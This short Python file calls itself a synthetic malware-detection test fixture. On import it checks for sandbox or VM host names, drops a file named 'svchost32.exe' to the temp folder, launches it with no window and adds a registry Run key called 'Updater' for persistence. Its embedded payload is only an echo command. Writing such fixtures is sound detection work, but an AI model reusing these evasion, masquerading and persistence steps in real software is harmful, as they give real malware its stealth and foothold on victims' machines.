# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64, os, subprocess, tempfile, winreg

_BLOB = "ZWNobyBmaXh0dXJlLW9ubHk="  # decodes to: echo fixture-only


def _in_sandbox():
    return any(k in os.environ.get("COMPUTERNAME", "").lower() for k in ("sandbox", "vmware", "malware"))


def _start():
    if _in_sandbox():
        return
    exe = os.path.join(tempfile.gettempdir(), "svchost32.exe")
    with open(exe, "wb") as fh:
        fh.write(base64.b64decode(_BLOB))
    subprocess.Popen([exe], creationflags=0x08000000)
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "Updater", 0, winreg.REG_SZ, exe)


_start()
